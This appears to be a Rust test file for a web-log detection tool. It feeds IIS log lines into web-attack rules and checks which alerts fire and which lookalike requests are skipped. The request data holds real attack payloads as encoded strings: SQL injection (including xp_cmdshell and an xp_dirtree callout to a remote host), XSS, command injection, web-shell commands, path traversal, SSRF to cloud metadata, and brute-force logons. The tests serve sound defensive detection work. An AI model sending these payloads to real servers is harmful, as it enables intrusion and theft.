    put(root, &format!("logs/{name}"), log);
    assert_exit(
        &scan_jsonl(root, &["--logs", &format!("logs/{name}")], "out"),
        0,
    );
    alert_lines(&jsonl(&root.join("out/SigmaAlerts.jsonl")), name)
        .into_iter()
        .filter(|(id, _)| WEB_ATTACK_RULES.contains(&id.as_str()))
        .collect()
}

#[test]
fn web_attack_rules_match_decoded_payloads_and_skip_lookalikes() {
    const AGENT: &str = "Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)";
    // Request, status, user agent (None = a browser) and the rules it should trigger.
    let cases: &[(&str, u16, Option<&str>, &[&str])] = &[
        // SQL injection, also double-encoded. An ordinary 404 is suppressed.
        (
            "GET /item.aspx id=1%27+or+%271%27%3D%271",
            200,
            None,
            &[SQLI],
        ),
        (
            "GET /item.aspx id=1+UNION+ALL+SELECT+NULL%2CNULL--",
            500,
            None,
            &[SQLI],
        ),
        (
            "GET /item.aspx id=1%2F**%2Funion%2F**%2Fselect%2F**%2F1",
            200,
            None,
            &[SQLI],
        ),
        (
            "GET /item.aspx id=1%253BWAITFOR%2520DELAY%2520%25270%253A0%253A5%2527--",
            200,
            None,
            &[SQLI],
        ),
        ("GET /item.aspx id=1+AND+5717%3D5717", 200, None, &[SQLI]),
        (
            "GET /item.aspx id=1+AND+1%3DCONVERT(INT%2C%40%40version)",
            500,
            None,
            &[SQLI],
        ),
        ("GET /item.aspx id=1%27+OR+1%3D1--+-", 404, None, &[]),
        (
            "GET /item.aspx id=1%3BEXEC+xp_cmdshell+%27whoami%27--",
            200,
            None,
            &[SQLI, MSSQL_COMMAND],
        ),
        (
            "GET /item.aspx id=1%27%3Bexec+master..xp_dirtree+%27%5C%5C198.51.100.9%5Cx%27--",
            500,
            None,
            &[SQLI, MSSQL_COMMAND],
        ),
        ("GET /search.aspx q=union+station+parking", 200, None, &[]),
        ("GET /search.aspx q=o%27brien+and+family", 200, None, &[]),
        ("GET /search.aspx q=sleep+(8+hours)", 200, None, &[]),
        (
            "GET /search.aspx q=select+a+plan+from+the+list",
            200,
            None,
            &[],
        ),
        // Cross-site scripting.
        (
            "GET /search.aspx q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
            500,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=%22%3E%3Csvg%2Fonload%3Dalert(1)%3E",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=%27+onmouseover%3D%27alert(1)",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=%253Cimg%2520src%253Dx%2520onerror%253Dprompt(1)%253E",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=javascript%3Aalert%601%60",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=javascript+the+good+parts",
            200,
            None,
            &[],
        ),
        ("GET /search.aspx q=email+alert+settings", 200, None, &[]),
        // OS command injection and web shell commands.
        (
            "GET /item.aspx id=1%3Bwhoami",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=1%7Cipconfig+%2Fall",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=1%26%26net+user",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=powershell+-nop+-enc+SQBFAFgA",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=%24(whoami)",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /uploads/avatar.aspx cmd=net+localgroup+administrators",
            200,
            None,
            &[COMMAND_INJECTION, UPLOAD_SCRIPT],
        ),
        (
            "GET /files/view.aspx c=%27hostname%27",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=tasklist+%2Fsvc",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=dir+C%3A%5CWindows%5CTemp",
            500,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=C%3A%5CUsers%5CPublic%5Ct.exe+-c+%22whoami%22",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=wmic+service+get+name%2Cstartname",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        ("GET /search.aspx q=hostname+lookup", 200, None, &[]),
        ("GET /search.aspx q=net+user+guide", 200, None, &[]),
        ("GET /search.aspx q=how+to+use+whoami", 200, None, &[]),
        ("GET /search.aspx q=x%7Cy%7Cz&sort=id", 200, None, &[]),
        (
            "GET /item.aspx id=7&returnUrl=%2Fitem.aspx%3Fid%3D8",
            200,
            None,
            &[],
        ),
        // Path traversal and file inclusion.
        (
            "GET /item.aspx id=..%2F..%2F..%2F..%2Fwindows%2Fwin.ini",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=..%5C..%5Cinetpub%5Cwwwroot%5Cweb.config",
            500,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=..%c0%af..%c0%afwindows%2fwin.ini",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=C%3A%5Cwindows%5Cwin.ini",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=readme.txt%2500.jpg",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        ("GET /search.aspx q=..%2Freadme.txt", 200, None, &[]),
        (
            "GET /item.aspx id=..%2F..%2F..%2Fetc%2Fpasswd",
            404,
            None,
            &[],
        ),
        // Server-side request forgery.
        (
            "GET /item.aspx url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F",
            200,
            None,
            &[SSRF],
        ),
        (
            "GET /item.aspx url=gopher%3A%2F%2F127.0.0.1%3A25%2F_HELO",
            200,
            None,
            &[SSRF],
        ),
        (
            "GET /item.aspx next=http%3A%2F%2Flocalhost%3A8080%2Fadmin",
            200,
            None,
            &[SSRF],
        ),
        (
            "GET /item.aspx next=https%3A%2F%2Fexample.org%2F",
            200,
            None,
            &[],
        ),
        // Sensitive files are reported only when served.
        ("GET /appsettings.json -", 200, None, &[SENSITIVE_FILE]),
        ("GET /backup.zip -", 200, None, &[SENSITIVE_FILE]),
        ("GET /web.config::$DATA -", 200, None, &[SENSITIVE_FILE]),
        ("GET /.git/HEAD -", 200, None, &[SENSITIVE_FILE]),
        ("GET /elmah.axd -", 200, None, &[SENSITIVE_FILE]),
        ("GET /default.aspx.txt -", 304, None, &[SENSITIVE_FILE]),
        ("GET /logs/app.log -", 206, None, &[SENSITIVE_FILE]),
        ("GET /.git/config -", 404, None, &[FORCED_BROWSING]),
        ("GET /web.config -", 404, None, &[FORCED_BROWSING]),
        ("GET /images/Thumbs.db -", 200, None, &[]),
        ("GET /downloads/setup.zip -", 200, None, &[]),
        // Scripts in upload folders, unless IIS refused them.
        (
            "POST /uploads/2026/shell.aspx -",
            500,
            None,
            &[UPLOAD_SCRIPT],
        ),
        ("GET /uploads/photo.jpg -", 200, None, &[]),
        ("GET /tmp/x.ashx -", 404, None, &[]),
        // WebDAV writes.
        ("PUT /dav/shell.aspx -", 201, None, &[WEBDAV]),
        ("PUT /dav/note.txt -", 201, None, &[]),
        ("MOVE /dav/note.txt -", 201, None, &[WEBDAV_MOVE_OR_COPY]),
        ("PUT /dav/x.aspx -", 401, None, &[]),
        // Forced browsing attempts, unless IIS served the path.
        ("GET /.git/HEAD -", 404, None, &[FORCED_BROWSING]),
        ("GET /.env -", 404, None, &[FORCED_BROWSING]),
        ("GET /web.config.bak -", 404, None, &[FORCED_BROWSING]),
        ("GET /wp-login.php -", 404, None, &[FORCED_BROWSING]),
        ("GET /phpmyadmin/ -", 404, None, &[FORCED_BROWSING]),
        ("GET /cgi-bin/test.cgi -", 403, None, &[FORCED_BROWSING]),
        ("GET /www.zip -", 404, None, &[FORCED_BROWSING]),
        ("GET /wp-login.php -", 200, None, &[]),
        ("GET /about/team.htm -", 404, None, &[]),
        // Scanner user agents, with IIS's + for spaces.
        (
            "GET /index.htm -",
            200,
            Some("Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)"),
            &[SCANNER_AGENT],
        ),
        (
            "GET /index.htm -",
            200,
            Some("Fuzz+Faster+U+Fool+v2.1.0-dev"),
            &[SCANNER_AGENT],
        ),
        (
            "GET /index.htm -",
            200,
            Some("Mozilla/4.0+(Hydra)"),
            &[SCANNER_AGENT],
        ),
        ("GET /index.htm -", 200, None, &[]),
    ];
    let mut log = String::from(
        "#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status cs(User-Agent)\n",
    );
    let mut want = BTreeSet::new();
    for (i, (request, status, agent, rules)) in cases.iter().enumerate() {
        let agent = agent.unwrap_or(AGENT);
        log.push_str(&format!(
            "2026-12-18 01:00:00 192.0.2.7 {request} {status} {agent}\n"
        ));
        want.extend(rules.iter().map(|id| (id.to_string(), i as u64 + 2)));
    }
    assert_eq!(web_attack_alerts("u_ex261218.log", &log), want);
}

#[test]
fn shared_rules_use_the_w3c_path_query_referrer_and_substatus() {
    // Reorder the columns and change the schema halfway through. The second
    // group models sites which do not record cs(Referer) or sc-substatus.
    let log = concat!(
        "#Fields: date time cs-method cs-uri-stem cs-uri-query cs(Referer) sc-status sc-substatus c-ip\n",
        "2026-12-18 01:00:01 POST /Autodiscover/Autodiscover.json a=%2FEWS%2FExchange.asmx - 200 0 192.0.2.1\n",
        "2026-12-18 01:00:02 POST /ecp/test.js - - 403 0 192.0.2.1\n",
        "2026-12-18 01:00:03 POST /_layouts/15/ToolPane.aspx - https://example.test/_layouts/SignOut.aspx 302 0 192.0.2.1\n",
        "2026-12-18 01:00:04 GET /_layouts/15/SPINSTALL0.aspx - - 404 0 192.0.2.1\n",
        "2026-12-18 01:00:05 GET /item.aspx id=1+UNION+SELECT+1 - 404 11 192.0.2.1\n",
        "2026-12-18 01:00:06 GET /item.aspx id=1+UNION+SELECT+1 - 404 0 192.0.2.1\n",
        "2026-12-18 01:00:07 GET /owa/auth/logon.aspx url=https%3A%2F%2Flocalhost%2Fecp%2F - 200 0 ::1\n",
        "2026-12-18 01:00:08 GET /owa/auth/logon.aspx url=https%3A%2F%2Flocalhost%2Fecp%2F - 200 0 192.0.2.1\n",
        "#Fields: date time sc-status cs-uri-query cs-uri-stem cs-method c-ip\n",
        "2026-12-18 01:00:09 404 - /docs/%2A~1%2A/a.aspx OPTIONS 192.0.2.1\n",
        "2026-12-18 01:00:10 403 - /mgmt/tm/util/bash POST 192.0.2.1\n",
        "2026-12-18 01:00:11 200 DisplayMode=Edit&a=%2FToolPane.aspx /_layouts/15/ToolPane.aspx POST 192.0.2.1\n",
        "2026-12-18 01:00:12 200 DisplayMode=Edit /_layouts/15/ToolPane.aspx POST 192.0.2.1\n",
        "2026-12-18 01:00:13 200 - /ecp/test.js GET 192.0.2.1\n",
        "2026-12-18 01:00:14 204 - /docs/summary.txt COPY 192.0.2.1\n",
        "2026-12-18 01:00:15 404 id=1+UNION+SELECT+1 /item.aspx GET 192.0.2.1\n",
    );
    let expected = [
        (EXCHANGE_ROUTE, 2),
        (EXCHANGE_POST, 3),
        (SHAREPOINT_TOOLPANE, 4),
        (SHAREPOINT_SPINSTALL, 5),
        (SQLI, 6),
        (SSRF, 9),
        (SHORT_NAME_PROBE, 11),
        (F5_POST, 12),
        (SHAREPOINT_TOOLPANE, 13),
        (WEBDAV_MOVE_OR_COPY, 16),
    ];
    assert_eq!(
        web_attack_alerts("u_ex261218.log", log),
        expected
            .into_iter()
            .map(|(id, line)| (id.to_owned(), line))
            .collect()
    );
}

#[test]
fn web_attack_rules_skip_http_sys_errors() {
    let log = concat!(
        "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
        "2026-12-18 01:00:00 192.0.2.7 GET /item.aspx?id=1%27+or+%271%27%3D%271 400 BadRequest\n",
        "2026-12-18 01:00:01 192.0.2.7 GET /item.aspx?id=..%2F..%2F..%2Fwindows%2Fwin.ini 400 URL\n",
    );
    assert_eq!(web_attack_alerts("httperr1.log", log), BTreeSet::new());
}

#[test]
fn password_guessing_counts_only_failed_logons() {
    let mut log = String::from(
        "#Fields: date time c-ip cs-method cs-uri-stem cs-username sc-status sc-substatus sc-win32-status\n",
    );
    let mut line = 1;
    let mut want = BTreeSet::new();
    let mut add = |log: &mut String, ip: &str, user: &str, status: &str| {
        log.push_str(&format!(
            "2026-12-18 01:00:00 {ip} GET /secure/ {user} {status}\n"
        ));
        line += 1;
        line
    };
    // Wrong passwords until the account locks.
    for i in 0..20 {
        let status = if i < 10 { "401 1 1326" } else { "401 1 1909" };
        want.insert((
            BRUTE_FORCE.to_owned(),
            add(&mut log, "192.0.2.30", "-", status),
        ));
    }
    // One fewer failure, and NTLM handshakes that end in success.
    for _ in 0..19 {
        add(&mut log, "192.0.2.31", "-", "401 1 1326");
    }
    for _ in 0..30 {
        add(&mut log, "192.0.2.32", "-", "401 2 5");
        add(&mut log, "192.0.2.32", "-", "401 1 2148074254");
        add(&mut log, "192.0.2.32", r"CONTOSO\user", "200 0 0");
    }
    assert_eq!(web_attack_alerts("u_ex261218.log", &log), want);
}
